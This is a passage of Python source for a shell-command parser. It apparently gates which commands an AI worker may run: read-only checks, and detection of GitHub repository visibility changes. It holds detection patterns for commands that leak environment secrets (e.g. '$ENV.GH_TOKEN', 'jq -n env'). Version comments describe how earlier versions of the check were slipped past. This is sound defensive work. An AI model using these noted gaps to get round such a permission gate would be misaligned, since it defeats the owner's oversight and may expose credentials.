            index = stop.end()
            if char == "c" and starts_command(text, at):
                stack.append("case")
            elif char == "e" and stack[-1] == "case" and starts_command(text, at):
                stack.pop()
        elif char == "(":
            arithmetic += text.startswith("((", at)
            stack.append("(")
        elif char == ")":  # (In a case, a pattern's `)` without its `(` ends nothing.)
            arithmetic -= bool(arithmetic and text.startswith("))", at))
            if stack[-1] != "case":
                stack.pop()
        elif char == "<" and not arithmetic and (heredoc := heredoc_at(text, at)):
            pending.append(heredoc[:3])
            index = heredoc[3]
        elif char == "\n" and pending:
            index = bodies_end(text, index, pending)[0]
            pending = []
        if not stack:
            return at, index
    return len(text), len(text)


def substitution_end(text: str, index: int) -> tuple[int, int]:
    """Where the `$(…)` whose text starts at `index` ends: the end of what it runs, and past its
    `)` (the text's end for both when it never closes); see construct_end."""
    return construct_end(text, index, "$(")


def backquote_end(text: str, index: int) -> tuple[int, int]:
    """Where the `` `…` `` whose text starts at `index` ends: the end of what it runs, and past
    its closing backquote (the text's end for both when it never closes)."""
    while stop := BACKQUOTE_STOPS.search(text, index):
        if text[stop.start()] == "`":
            return stop.start(), stop.end()
        index = stop.start() + 2
    return len(text), len(text)


def without_substitutions(text: str, quoted: bool = False) -> tuple[str, list[str]]:
    """A command line with each command substitution in it (`$(…)`, `` `…` ``, unquoted or in
    double quotes, not in single quotes: there text is only text) put as MADE_UP, in the word
    it stood in (a variable for one that says a folder: MADE_FOLDERS), and what each runs:
    lines of their own. `quoted`: all of the text is in double quotes (a heredoc's
    body)."""
    if "$(" not in text and "`" not in text:
        return text, []
    kept, bodies, quote, index = [], [], '"' if quoted else "", 0
    while index < len(text):
        if quote == "'":
            end = text.find("'", index)
            end = len(text) if end < 0 else end + 1
            kept.append(text[index:end])
            index, quote = end, ""
            continue
        at, _ = plain_run(text, index, SUBSTITUTION_STOPS)
        if at > index:
            kept.append(text[index:at])
            index = at
            continue
        char = text[index]
        if char == "\\":
            kept.append(text[index : index + 2])
            index += 2
            continue
        if text.startswith("$(", index) or char == "`":
            start = index + (2 if char == "$" else 1)
            ending = substitution_end if char == "$" else backquote_end
            end, index = ending(text, start)
            body = text[start:end]
            bodies.append(body)
            made = MADE_FOLDERS.get(" ".join(body.split())) if len(body) < 64 else None
            kept.append(made or (CURRENT if current_query(body) else MADE_UP))
            continue
        if char in "'\"" and not quoted:
            quote = "" if quote == char else (quote or char)
        kept.append(char)
        index += 1
    return "".join(kept), bodies


def redirection_free(words: list[str]) -> list[str]:
    """A simple command's words without its redirections (`> log`, `2>/dev/null`, `<<EOF`,
    `main>/dev/null`: the word before the operator stays; a quoted `>` is text: Redirecting):
    they name files, not branches. A long command's (MOST_WORDS_READ) of no `<` or `>`, which
    each such word holds, at once: all of them."""
    if len(words) >= MOST_WORDS_READ:
        joined = "\x00".join(words)
        if "<" not in joined and ">" not in joined:
            return list(words)
    return words_free(words)


def words_free(words: Iterable[str]) -> list[str]:
    """redirection_free's reading of a command's words."""
    kept, target = [], False
    for word in words:
        if target:
            target = False
            continue
        if not isinstance(word, Redirecting):
            kept.append(word)
            continue
        at = word.at
        rest = word[at:]
        target = not rest.endswith("&-") and not rest.strip("<>&|-")  # Its file: the next word.
        if word[:at] and not word[:at].isdigit():  # Not a file descriptor's number (`2>`).
            kept.append(word[:at])
    return kept


class Separator(str):
    """A word of a line that is a separator (`;`, `&&`, `|`, `(`…), not quoted: a quoted `";"`
    is a word like any other."""


class Assignment(str):
    """A word the shell takes for an assignment (`NAME=…`, `NAME+=…`, `NAME[…]=…`: its name
    and `=` unquoted); `"B"=x` and `B\\=x` are a command's name instead."""


class Redirecting(str):
    """A word with an unquoted `<` or `>` in it (a redirection), the first at `at`; a quoted
    one is text (`'a > b'`)."""

    at = 0


class Splitting(str):
    """A word with a variable or a substitution in it, unquoted: what it holds is split into
    words (`$B`, not `"$B"`); with a quoted part (`quoted`), it is a word even when empty."""

    quoted = False


class Expanding(str):
    """A word the shell may make other words of as it runs: a pattern unquoted in it (`*`, `?`,
    `[`, braces), or `~` or zsh's `=` unquoted first (`~` is the home folder's path). Its text as
    written is what it says only without one (a comment's words: RC6-1, QA's RC6-O3)."""


# What makes a word Expanding: a pattern's character in a run of it unquoted (words_read).
EXPANDS = re.compile(r"[*?\[{]")


def made_word(
    pieces: list[str],
    at: int,
    assignment: bool,
    splits: bool = False,
    quoted: bool = False,
    expands: bool = False,
) -> str:
    text = "".join(pieces)
    if at >= 0:
        word = Redirecting(text)
        word.at = at
        return word
    if assignment:
        return Assignment(text)
    if splits:
        split = Splitting(text)
        split.quoted = quoted
        return split
    if expands:
        return Expanding(text)
    return text


ASSIGNING = re.compile(r"[A-Za-z_][A-Za-z0-9_]*(?:\[[^\]\s'\"\\]*\])?\+?=")


PLAIN_RUN = re.compile(r"[^\s'\"\\" + re.escape(SEPARATORS) + "]+")
# A run of blanks, or of separators, read at once (0.1.77 RC1's CI: a line of `;` read whole by
# words_read went over them a character at a time, 39 times slower at 200,000 characters).
BLANK_RUN = re.compile(r"[ \t\r]+")
SEPARATOR_RUN = re.compile("[" + re.escape(SEPARATORS) + "]+")
REDIRECTS = re.compile(r"[<>]")


def shell_words(text: str) -> list[str]:
    """`text`'s words as `shlex.shlex(text, posix=True, punctuation_chars=SEPARATORS)` reads
    them with only " \\t\\r" for whitespace, whitespace_split and no commenters: quotes and
    backslashes resolved, a run of SEPARATORS one word. In linear time (shlex adds to a word a
    character at a time: a long word takes quadratic time). ValueError where shlex raises one
    (an unclosed quote, a backslash at the end); TooComplexError past MOST_TOKENS words. Read
    once a text (text_words), and a long stretch of one once wherever it stands (stretches)."""
    return list(text_words(text))


# A text is read a stretch at a time, each between two runs of its separators (stretches),
# and one STRETCH_FROM long or longer once wherever it stands (stretch_words): a part of a line
# read alone (gated_parts) is not read again. But one where a word is read past a separator
# (ACROSS: `B=(x)` an array, `B[;]=x` an assignment) or that may hold more than MOST_TOKENS
# words (each of its words ends at a space, a separator or its end: at most as many as those,
# and its separators): read whole, as each was before (0.1.73 RC4, CI's full-size job).
STRETCH_FROM = 1024
ACROSS = re.compile(
    r"=\(|[A-Za-z_][A-Za-z0-9_]*\[[^\]\s'\"\\]*[" + re.escape(SEPARATORS) + r"][^\]\s'\"\\]*\]\+?="
)
STRETCH_STOPS = re.compile(r"[\\'\"]|[" + re.escape(SEPARATORS) + "]+")


@functools.lru_cache(maxsize=16)
def text_words(text: str) -> tuple[str, ...]:
    """shell_words' words of a text, kept, each function's head parted from its body
    (function_heads)."""
    words = words_of(text)
    if "((" in text and REDIRECTS.search(text):
        words = arithmetic_read(words)
    if "function" in text or ")" in text:
        return tuple(function_heads(words))
    return tuple(words)


def arithmetic_read(words: Sequence[str]) -> list[str]:
    """A text's words with those of arithmetic (`((1<<2))`, `for ((i=1; i<9; i++))`) holding no
    redirection: `<`, `>`, `<<` and `>>` compare and shift there (0.1.82: `((1<<2))` was read as a
    heredoc on descriptor 1, so a `sh -c '…'` after it as a shell fed code the floor can't read).
    Arithmetic is what bash and zsh take for it: two `(` with nothing between them closed by two
    `)` with nothing between them; two subshells, one in the other (`((a) < f)`), are read as
    before, as is one that names a shell or a descriptor (`<&3`): a `sh` without arithmetic runs
    it."""
    out = list(words)
    opened: list[tuple[int, int]] = []  # (Each `(` not closed yet: its word, where in it.)
    closed: tuple[tuple[int, int], tuple[int, int]] | None = None  # (The last pair closed.)
    spans: list[tuple[int, int]] = []  # (The outermost arithmetic: from its word to its end's.)
    for at, word in enumerate(words):
        if not isinstance(word, Separator):
            continue
        for index, char in enumerate(word):
            if char == "(":
                opened.append((at, index))
            elif char == ")" and opened:
                start = opened.pop()
                if closed == ((start[0], start[1] + 1), (at, index - 1)):
                    while spans and spans[-1][0] >= start[0]:
                        spans.pop()
                    spans.append((start[0], at))
                closed = (start, (at, index))
    for start, end in spans:
        inside = words[start + 1 : end]
        if fed_named(squashed(" ".join(inside))) or any(
            isinstance(word, Redirecting) and word[-1:] == "<" and following[:1] == "&"
            for word, following in itertools.pairwise(inside)
        ):
            continue
        for at in range(start + 1, end):
            if isinstance(words[at], Redirecting):
                out[at] = str(words[at])
    return out


def words_of(text: str) -> list[str]:
    """text_words' reading of a text: a long one a stretch at a time."""
    spaces = text.count(" ") + text.count("\t") + text.count("\r")
    separators = sum(map(text.count, SEPARATORS))
    if (
        len(text) < STRETCH_FROM
        or spaces + separators >= MOST_TOKENS
        or (("=(" in text or "[" in text) and ACROSS.search(text))
    ):
        return words_read(text)
    if spaces + 2 * separators < MOST_TOKENS:
        return stretch_read(text)
    # (By the count above, which takes each separator for a word's end too, it may hold
    # MOST_TOKENS words: 30,000 `PATH=/x:$PATH;`, 0.1.76. Read a stretch at a time while under
    # them; where that raises, or reaches them, the whole text is read as before, and says what
    # it is.)
    try:
        return stretch_read(text, MOST_TOKENS)
    except (ValueError, TooComplexError):
        return words_read(text)


def stretch_read(text: str, most: int | None = None) -> list[str]:
    """words_of's reading of a text a stretch at a time; TooComplexError once it has `most`
    words."""
    words: list[str] = []
    # (A short stretch the text holds again, read once: a run of `function f { ls; }` was read
    # one stretch at a time, each anew, 0.1.75.)
    read: dict[str, list[str]] = {}
    for stretch, run in stretches(text):
        if len(stretch) >= STRETCH_FROM:
            words += stretch_words(trimmed(stretch))
        elif (found := read.get(stretch)) is not None:
            words += found
        else:
            words += read.setdefault(stretch, words_read(stretch))
        if run:
            words.append(Separator(run))
        if most is not None and len(words) >= most:
            raise TooComplexError
    return words


# What a function's body starts with after its head's names (`function f { … }`; bash takes `{`,
# zsh a compound command, or the command after a `;`): function_heads.
BODY_OPENERS = frozenset({"{", "[[", "if", "for", "while", "until", "case", "select", "repeat"})


def function_heads(words: Sequence[str]) -> list[str]:
    """A text's words with each function's head parted from its body by a `()`, as `function f()
    { … }` writes it (0.1.73 RC6-3: `function f { gh auth token; }` was read as words of a
    command named `function`, its body's first command among them): `function` where a command
    starts and its names (zsh's `function f g { … }`, its `function { … } args` run at once), up
    to the body (BODY_OPENERS); and a brace against the body's first word after `()` parted from
    it (zsh's `f(){gh …; }`)."""
    out: list[str] = []
    start, head, body = True, False, False
    for word in words:
        if isinstance(word, Separator):
            start, head, body = True, False, "()" in word
            out.append(word)
            continue
        if body and word[:1] == "{" and len(word) > 1 and not isinstance(word, Redirecting):
            out.append("{")
            word = Splitting(word[1:]) if isinstance(word, Splitting) else str(word[1:])
        body = False
        if head:
            if word not in BODY_OPENERS:
                out.append(word)  # (A name.)
                continue
            out.append(Separator("()"))
            head = False
        elif start and word == "function":
            out.append(word)
            start, head = False, True
            continue
        start = start and word in KEYWORDS
        out.append(word)
    return out


def stretches(text: str) -> list[tuple[str, str]]:
    """A text's stretches between its runs of SEPARATORS, as shell_words reads them (none in a
    quote or after a backslash), each with the run after it ("" for the last); from a quote
    that doesn't close, or a backslash at the end, the rest is one."""
    found: list[tuple[str, str]] = []
    start = index = 0
    while stop := STRETCH_STOPS.search(text, index):
        at, char = stop.start(), text[stop.start()]
        if char == "\\":
            index = at + 2
        elif char == "'":
            if (index := text.find("'", at + 1) + 1) == 0:
                break
        elif char == '"':
            if (index := double_quote_end(text, at + 1)) < 0:
                break
        else:
            found.append((text[start:at], stop.group()))
            start = index = stop.end()
    found.append((text[start:], ""))
    return found


def double_quote_end(text: str, index: int) -> int:
    """Past the `"` that closes a double quote whose text starts at `index`, a backslash's
    character in it read as one (as shell_words reads it); -1 where none does."""
    while stop := QUOTED_STOPS.search(text, index):
        if text[stop.start()] == '"':
            return stop.end()
        if stop.start() + 1 == len(text):
            return -1
        index = stop.start() + 2
    return -1


def trimmed(stretch: str) -> str:
    """A stretch without the spaces it starts and ends with (none of which makes or ends a
    word), but one a backslash before it keeps: what stretch_words knows it by."""
    stretch = stretch.lstrip(" \t\r")
    kept = stretch.rstrip(" \t\r")
    return kept if kept[-1:] != "\\" else stretch


@functools.lru_cache(maxsize=64)
def stretch_words(stretch: str) -> tuple[str, ...]:
    """A long stretch's words (see text_words), kept."""
    return tuple(words_read(stretch))


def words_read(text: str) -> list[str]:
    """shell_words' reading of a text, a character run at a time."""
    words: list[str] = []
    index, size = 0, len(text)
    while index < size:
        if len(words) > MOST_TOKENS:
            raise TooComplexError
        char = text[index]
        if char in " \t\r":
            blank = BLANK_RUN.match(text, index)
            index = blank.end() if blank else index + 1
            continue
        if char in SEPARATORS:
            run = SEPARATOR_RUN.match(text, index)
            end = run.end() if run else index + 1
            words.append(Separator(text[index:end]))
            index = end
            continue
        word: list[str] = []
        at, assignment, splits = -1, bool(ASSIGNING.match(text, index)), False
        quoted = expands = False
        while index < size:
            char = text[index]
            if char in " \t\r" or char in SEPARATORS:
                break
            quoted = quoted or char in "\\'\""
            if char == "\\":
                if index + 1 == size:
                    raise ValueError("No escaped character")
                word.append(text[index + 1])
                index += 2
            elif char == "'":
                end = text.find("'", index + 1)
                if end < 0:
                    raise ValueError("No closing quotation")
                word.append(text[index + 1 : end])
                index = end + 1
            elif char == '"':
                index += 1
                while True:
                    stop = QUOTED_STOPS.search(text, index)
                    if stop is None:
                        raise ValueError("No closing quotation")
                    end = stop.start()
                    word.append(text[index:end])
                    if text[end] == '"':
                        index = end + 1
                        break
                    if end + 1 == size:
                        raise ValueError("No escaped character")
                    escaped = text[end + 1]
                    word.append(escaped if escaped in '"\\' else "\\" + escaped)
                    index = end + 2
            elif found := PLAIN_RUN.match(text, index):
                piece = found.group()
                if at < 0 and (redirects := REDIRECTS.search(piece)):
                    at = sum(map(len, word)) + redirects.start()
                splits = splits or "$" in piece or MADE_UP in piece
                expands = (
                    expands or (not word and piece[0] in "~=") or EXPANDS.search(piece) is not None
                )
                word.append(piece)
                index = found.end()
            else:  # Whitespace shlex does not split at (`\n` is a separator, `\f` a character).
                word.append(char)
                index += 1
        # (`B=(x)`: an array, no assignment of a word.)
        array = assignment and index < size and text[index] == "(" and text[index - 1] == "="
        words.append(made_word(word, at, assignment and not array, splits, quoted, expands))
    return words


def marked(text: str) -> str:
    """A line with each `${…}` and `$'…'` outside quotes put as one piece of a word (`${\x02}`,
    `$\x02`: a variable's, as made_up reads it): what is in them (a `|`, a quote) splits
    nothing, as in bash (shell_words reads as shlex, which knows neither)."""
    if "${" not in text and "$'" not in text:
        return text
    out: list[str] = []
    at, size = 0, len(text)
    while at < size:
        char = text[at]
        if char in "'\"":
            end = at + 1
            while end < size and text[end] != char:
                end += 2 if char == '"' and text[end] == "\\" else 1
            out.append(text[at : end + 1])
            at = end + 1
        elif char == "\\":
            out.append(text[at : at + 2])
            at += 2
        elif char == "$" and text[at + 1 : at + 2] in {"{", "'"}:
            try:
                end = expansion_end(text, at)
            except ValueError:
                out.append(text[at:])
                break
            out.append("${\x02}" if text[at + 1] == "{" else "$\x02")
            at = end
        else:
            out.append(char)
            at += 1
    return "".join(out)


def expansion_end(text: str, start: int) -> int:
    """Where `${…}` (its braces nested, its quotes read) or `$'…'` (backslashes escaping, `\'`
    too) that starts at `start` ends. ValueError where it doesn't."""
    if text[start + 1] == "'":
        at = start + 2
        while at < len(text):
            if text[at] == "\\":
                at += 2
            elif text[at] == "'":
                return at + 1
            else:
                at += 1
        raise ValueError("No closing quotation")
    depth, at = 0, start + 1
    while at < len(text):
        char = text[at]
        if char == "\\":
            at += 2
            continue
        if char in "'\"":
            closing = text.find(char, at + 1)
            if closing < 0:
                raise ValueError("No closing quotation")
            at = closing + 1
            continue
        depth += {"{": 1, "}": -1}.get(char, 0)
        at += 1
        if depth == 0:
            return at
    raise ValueError("No closing brace")


def shell_commands(
    text: str, whole: bool = False
) -> tuple[list[tuple[str, list[str]]], list[str]] | None:
    """A command line as the shell splits it (heredoc bodies and comments dropped, quotes and
    backslashes resolved, a backslash-newline joined, redirections dropped): its simple
    commands, each with what joined it to the one before ("&&", ";", a newline… "" for the
    first) and its words, a command substitution MADE_UP in the word it stood in; and what
    those substitutions run, and those in heredocs that expand. None when it does not parse
    (an unclosed quote). `whole`: each command's redirections kept (Redirecting words, a file
    after one that names none), and a separator that ends the line kept as a command of no
    words. Read once a text (commands_parsed: the floor's readers each ask, again as the
    floor reads a line a second time for what never runs, gated_parts' parts too)."""
    parsed = commands_parsed(text, whole)
    if parsed is None:
        return None
    commands, inside = parsed
    return [(joiner, list(words)) for joiner, words in commands], list(inside)


@functools.lru_cache(maxsize=16)
def commands_parsed(
    text: str, whole: bool
) -> tuple[tuple[tuple[str, tuple[str, ...]], ...], tuple[str, ...]] | None:
    """shell_commands' reading of a text, kept."""
    unheredoc, heredocs = without_heredocs(text)
    plain, inside = without_substitutions(without_comments(unheredoc).replace("\\\n", ""))
    for body in heredocs:
        inside += without_substitutions(body, quoted=True)[1]
    try:
        tokens = shell_words(plain)
    except ValueError:
        return None
    commands: list[tuple[str, list[str]]] = []
    current: list[str] = []
    joiner = ""
    index = 0
    before: list[Any] = [None, None]  # (A command's words, and them without redirections.)

    def free(words: list[str]) -> list[str]:
        was = before[0]  # (Read once a run of the same: same_words.)
        if not (was and words and words[0] is was[0] and same_words(words, was)):
            before[:] = words, redirection_free(words)
        return before[1]

    while index < len(tokens):
        word = tokens[index]
        index += 1
        if not isinstance(word, Separator):
            current.append(word)
            continue
        following = tokens[index] if index < len(tokens) else Separator()
        is_word = not isinstance(following, Separator)
        last = current[-1] if current else ""
        if word == "&" and isinstance(last, Redirecting) and last[-1:] in {">", "<"} and is_word:
            current[-1] = made_word([last, "&", following], last.at, False)  # `2>&1`, `>&2`.
            index += 1
            continue
        if word == "&" and isinstance(following, Redirecting) and following.startswith(">"):
            current.append(made_word(["&", following], 0, False))  # `&>log`: a redirection.
            index += 1
            continue
        if current:
            commands.append((joiner, current if whole else free(current)))
            current, joiner = [], ""
        joiner += word
    if current:
        commands.append((joiner, current if whole else free(current)))
    elif whole and joiner:
        commands.append((joiner, []))
    return tuple((joiner, tuple(words)) for joiner, words in commands), tuple(inside)


# What a worker that is only planning (Claude's plan mode) may run: programs that read and
# write nothing, called without an option of theirs that writes or runs another program.
READING_PROGRAMS = frozenset({
    "cd", "ls", "cat", "head", "tail", "grep", "egrep", "fgrep", "rg", "wc", "pwd", "echo", "which",
    "stat", "sort", "uniq", "cut", "diff", "basename", "dirname", "realpath", "readlink", "true",
    "false", "find", "git",
})  # fmt: skip
WRITING_OPTIONS = {
    "sort": ("--output", "--compress-program"),
    "find": ("-delete", "-exec", "-execdir", "-ok", "-okdir", "-fprint", "-fprint0", "-fprintf",
             "-fls"),
    "rg": ("--pre", "--hostname-bin"),
}  # fmt: skip
GIT_READING = frozenset({
    "log", "status", "diff", "show", "rev-parse", "ls-files", "blame", "grep", "describe",
    "shortlog", "ls-tree", "cat-file", "merge-base", "rev-list",
})  # fmt: skip
GIT_READING_LISTS = {"branch": ("-a", "-r", "-v", "-vv", "--all", "--remotes", "--list",
                                "--show-current"), "remote": ("-v",)}  # fmt: skip
# git options that write or run another program: an output file, a pager command (git grep).
GIT_WRITING = ("--output", "-O", "--open-files-in-pager")


def reads_only(command: str) -> bool:
    """Whether a command line only reads: each of its commands one of READING_PROGRAMS (git's
    reading subcommands), with no option that writes (WRITING_OPTIONS; sort's -o however
    written; uniq's output file), nothing assigned or wrapped before it, no output redirected,
    no substitution and no heredoc. Anything else, or what does not parse: False."""
    unheredoc, heredocs = without_heredocs(command)
    if heredocs or ">(" in command or len(command) > MOST_LINE:
        return False
    parsed = shell_commands(command)
    if parsed is None or parsed[1]:
        return False
    try:
        words = shell_words(without_comments(unheredoc))
    except ValueError:
        return False
    if not discarded_output(words):
        return False
    for _, command_words in parsed[0]:
        name, start = command_name(command_words)
        arguments = command_words[start:]
        if start != 1 or name not in READING_PROGRAMS or not reads_with(name, arguments):
            return False
    return True


def reads_with(name: str, arguments: list[str]) -> bool:
    """Whether a reading program's arguments write nothing (reads_only, checks_only): no option
    that writes (WRITING_OPTIONS; sort's -o however written; uniq's output file), git's reading
    subcommands."""
    if any(names_option(word, WRITING_OPTIONS.get(name, ())) for word in arguments):
        return False
    if name == "sort" and any("o" in word for word in short_options(arguments)):
        return False
    if name == "uniq" and len(operands(arguments)) > 1:
        return False  # (Its second file is written; a number for -f, -s, -w is taken so too.)
    return name != "git" or git_reads(arguments)


def operands(arguments: list[str]) -> list[str]:
    """A command's operands, as a program that reads options first reads them: each word not an
    option, `-` (the standard input, or output) among them, and every word after `--` (0.1.79,
    R2-1: `uniq - FILE` writes FILE, its `-` input not counted, so it passed as only reading)."""
    found, ended = [], False
    for word in arguments:
        if ended or word == "-" or not word.startswith("-"):
            found.append(word)
        elif word == "--":
            ended = True
    return found


# What a worker's check after a command the owner allowed may run on that OK (0.1.78 RC1's P1-1:
# a release read free alone, by GitHub's word from before the line ran, published after the
# change of visibility the owner allowed made its repository public): only what reads.
# READING_PROGRAMS but `cd` (it moves) and `find` (it may run a program), with `test`, `[`,
# `sleep`, `jq`, and (0.1.79, R2-4: honest checks that asked again) `printf`, `date`, the
# checksums, `du`, `whoami`, `uname`, git's `ls-remote`, each without its forms that write or
# run something (checks_with); gh's commands that only read (GH_CHECKS of GH_CHECKED's groups,
# the verb right after the group, and `gh run watch`; `gh api` with no method but GET or HEAD,
# no field, no input, never GraphQL), with no `--jq` or template that reads the environment.
CHECKING_PROGRAMS = (READING_PROGRAMS - {"cd", "find"}) | {
    "test", "[", "sleep", "jq", "printf", "date", "sha1sum", "sha256sum", "sha512sum", "shasum",
    "md5", "md5sum", "du", "whoami", "uname",
}  # fmt: skip
GH_CHECKED = frozenset({"repo", "pr", "issue", "release", "run", "workflow", "label", "gist"})
GH_CHECKS = frozenset({"view", "list", "status", "diff", "checks"})
GH_CHECKS_MORE = frozenset({("run", "watch")})
CHECKSUMS = frozenset({"sha1sum", "sha256sum", "sha512sum", "shasum", "md5", "md5sum"})
# What prints the environment's values, in a jq program or gh's `--jq` and templates (R2-3: `jq -n
# env`, `$ENV.GH_TOKEN`), as jq reads them (0.1.79 RC1's QA, R1-2: any "env" in a word asked
# again, `.environment` and `.envName` too): the builtin `env`, no field (`.env`) nor part of a
# name, and the variable `$ENV`.
NAMES_ENV = re.compile(r"(?<![\w.$])env\b|\$\s*ENV\b")
# date's options, as GNU's and BSD's date read them (checks_with; R1-2: `-Iseconds`, `-d @…`
# asked again): those that take a value (a date to show, a file to read, an adjustment), those
# that take none, and the one that sets the clock. `-I` takes its format attached, if any.
DATE_VALUED = ("--date", "--file", "--rfc-3339", "--reference")
DATE_LONG = (*DATE_VALUED, "--debug", "--rfc-email", "--utc", "--universal", "--resolution",
             "--iso-8601", "--help", "--version", "--set")  # fmt: skip
DATE_VALUED_SHORT = frozenset("dfrv")
DATE_FLAGS_SHORT = frozenset("uRjn")


def date_reads(arguments: list[str]) -> bool:
    """Whether `date` only shows a date, with these arguments: no `-s`/`--set` (however
    abbreviated, in a cluster too: `-us`), no option it doesn't know, and no operand but its
    `+format` (another is a date to set). An option's value is read as its value (`-d @1…`, `-r
    FILE`, `--date=…`), `-I`'s attached format too (`-Iseconds`)."""
    at, ended, given = 0, False, []
    while at < len(arguments):
        word = arguments[at]
        at += 1
        if ended or word == "-" or not word.startswith("-"):
            given.append(word)
        elif word == "--":
            ended = True
        elif word.startswith("--"):
            name, valued, _ = word.partition("=")
            found = [option for option in DATE_LONG if option.startswith(name)]
            option = name if name in DATE_LONG else found[0] if len(found) == 1 else ""
            if not option or option == "--set":
                return False
            if option in DATE_VALUED and not valued:
                at += 1
        else:
            for index, letter in enumerate(word[1:], 1):
                if letter in DATE_VALUED_SHORT:
                    at += index == len(word) - 1  # (Its value the next word, if not attached.)
                    break
                if letter == "I":
                    break  # (Its format attached, if any.)
                if letter not in DATE_FLAGS_SHORT:
                    return False  # (`-s`, or one it doesn't know.)
    return all(word.startswith("+") for word in given)


def checks_with(name: str, arguments: list[str]) -> bool:
    """Whether a check's program, as given these arguments, writes nothing and runs nothing
    (checks_only; beyond reads_with): `printf` without bash's `-v` (it sets a variable); `date`
    that only shows a date (date_reads); a checksum
    without `-c`/`--check` (it reads the files a list names); `jq` with no program that reads
    the environment (NAMES_ENV), none from a file (`-f`) and no library (`-L`); git's
    `ls-remote` without `--upload-pack`/`-u` or `--exec`, a program it runs."""
    shorts = "".join(word[1:] for word in arguments if word.startswith("-") and word[1:2] != "-")
    longs = [word for word in arguments if word.startswith("--")]
    if name == "printf":
        return not any(word.startswith("-v") for word in arguments)
    if name == "date":
        return date_reads(arguments)
    if name in CHECKSUMS:
        return "c" not in shorts and not any(word.startswith("--c") for word in longs)
    if name == "jq":
        return (
            not any(NAMES_ENV.search(word) for word in arguments)
            and "f" not in shorts
            and "L" not in shorts
            and not any(word.startswith(("--f", "--l")) for word in longs)
        )
    if name == "git" and arguments[:1] == ["ls-remote"]:
        return "u" not in shorts and not any(word.startswith(("--u", "--e")) for word in longs)
    return reads_with(name, arguments)


def gh_formats(arguments: list[str]) -> list[str]:
    """What gh's `--jq`/`-q` and `--template`/`-t` are given, as gh reads them (`-q .x`,
    `--jq=.x`, `-q.x`)."""
    found = []
    for at, word in enumerate(arguments):
        if word in {"--jq", "-q", "--template", "-t"}:
            found.append(arguments[at + 1] if at + 1 < len(arguments) else "")
        elif word.startswith(("--jq=", "--template=")):
            found.append(word.partition("=")[2])
        elif word[:2] in {"-q", "-t"} and len(word) > 2:
            found.append(word[2:])
    return found


def checks_only(command: str) -> bool:
    """Whether a line only reads, as a check of what ran before it does (CHECKING_PROGRAMS, as
    reads_only reads them; gh's reads: GH_CHECKS, `gh api` GETs): nothing assigned or wrapped
    before a command, no output redirected to a file, no substitution, no heredoc. Anything
    else, or what does not parse: False."""
    unheredoc, heredocs = without_heredocs(command)
    if heredocs or "<(" in command or ">(" in command or len(command) > MOST_LINE:
        return False
    parsed = shell_commands(command)
    if parsed is None or parsed[1]:
        return False
    try:
        words = shell_words(without_comments(unheredoc))
    except ValueError:
        return False
    if not discarded_output(words):
        return False
    for _, command_words in parsed[0]:
        name, start = command_name(command_words)
        arguments = command_words[start:]
        if start != 1:
            return False
        if name == "gh":
            if not gh_checks(arguments):
                return False
        elif name not in CHECKING_PROGRAMS or not checks_with(name, arguments):
            return False
    return True


# The start of a full URL of GitHub's API (github.com's, or a server's own `/api/v3`).
API_URL = re.compile(r"^https?://(?:api\.github\.com|[^/\s]+/api/v3)/", re.IGNORECASE)
# GraphQL's mutation that may change a repository's visibility (gql_visibility).
GQL_VISIBILITY_FIELD = "updateRepository"


def gql_visibility(query: str) -> bool | None:
    """Whether a GraphQL document may change a repository's visibility, read as the floor reads
    one (mutation_fields, gql_tokens): a mutation's `updateRepository` with `visibility`, or a
    variable that may hold it, among its arguments. None for a document not read whole. What its
    strings and comments say changes nothing (0.1.80, R4-1 of 0.1.79 RC4's QA: an allowed
    comment whose body said "visibility" counted every repository the worker's tasks created as
    public)."""
    fields = mutation_fields(query)
    if fields is None:
        return None
    if GQL_VISIBILITY_FIELD not in fields:
        return False
    tokens = gql_tokens(query) or []
    for at, (kind, said) in enumerate(tokens):
        if (kind, said) != ("name", GQL_VISIBILITY_FIELD) or tokens[at + 1 : at + 2] != [
            ("punct", "(")
        ]:
            continue
        depth = 0
        for kind, said in tokens[at + 1 :]:
            if (kind, said) == ("punct", "("):
                depth += 1
            elif (kind, said) == ("punct", ")"):
                depth -= 1
                if not depth:
                    break
            elif (kind, said) in {("name", "visibility"), ("punct", "$")}:
                return True
    return False


def unread(word: str) -> bool:
    """Whether a word holds what the line makes up as it runs: a substitution, a variable."""
    return MADE_UP in word or "$" in word or isinstance(word, Splitting)


def visibility_read(command: str, depth: int = 0) -> tuple[set[str], bool]:
    """The repositories a line changes the visibility of, as read ("owner/repo", lowercase; ""
    for one it doesn't name: gh's `{owner}/{repo}` or `:owner/:repo`, a variable, a body from
    `--input` or a field whose name it makes up that may hold it, xargs' input), and whether it
    runs what can't be read that may change one (a script it makes up for `sh -c`, `bash -c`:
    inner_scripts; `eval` of words it makes up; a command it makes up, `sh -c "$CMD"`'s; a
    GraphQL document from a file, an input or a variable). Read: `gh repo edit … --visibility`,
    a `gh api` write of `visibility` or `private` to a repository by path or full URL, a GraphQL
    mutation that may (updateRepository); and so in the scripts its commands give a shell,
    `eval`'s words and its substitutions. Each read in that command's own words: never
    another's message text, a comment's body, a release's notes (0.1.79 RC1's QA, R1-1:
    "visibility: public" in an allowed comment counted every repository the worker's tasks
    created as public). PRE-3: as the owner's OK of one runs, the record of a repository its
    task created says public, not private as created (Approvals.made_public: "" on any card's
    line, what can't be read on a card for a change of visibility only: 0.1.79 RC3's QA, R3-1);
    0.1.79, R2-2: a full URL, `sh -c`, `eval`."""
    parsed = shell_commands(command)
    found: set[str] = set()
    blind = False
    nested = depth < MOST_NESTED

    def read(script: str):
        nonlocal blind
        names, unseen = visibility_read(script, depth + 1)
        found.update(names)
        blind = blind or unseen

    for script in parsed[1] if parsed and nested else []:
        read(script)
    for _, words in parsed[0] if parsed else []:
        for script in inner_scripts(list(words)) if nested else []:
            if MADE_UP in script:
                blind = True
            else:
                read(script)
        rest, xargs = unwrapped(list(words))
        if not rest:
            continue
        if unread(rest[0]):  # (A command it makes up as it runs: `sh -c "$CMD"`.)
            blind = True
            continue
        if program_of(rest[0]) == "eval" and nested:
            given = list(rest[1:])
            if any(map(unread, given)):
                blind = True
            else:
                read(" ".join(given))
            continue
        if program_of(rest[0]) == "trap" and nested:
            if (code := trap_code(rest)) is not None:
                blind = blind or unread(code)
                if not unread(code):
                    read(code)
            continue
        if program_of(rest[0]) != "gh":
            continue
        arguments = list(rest[1:])
        if arguments[:2] == ["repo", "edit"]:
            if any(word.partition("=")[0] == "--visibility" for word in arguments[2:]):
                named = arguments[2] if len(arguments) > 2 else ""
                found.add("" if named.startswith("-") or xargs else github_name(named))
        elif arguments[:1] == ["api"]:
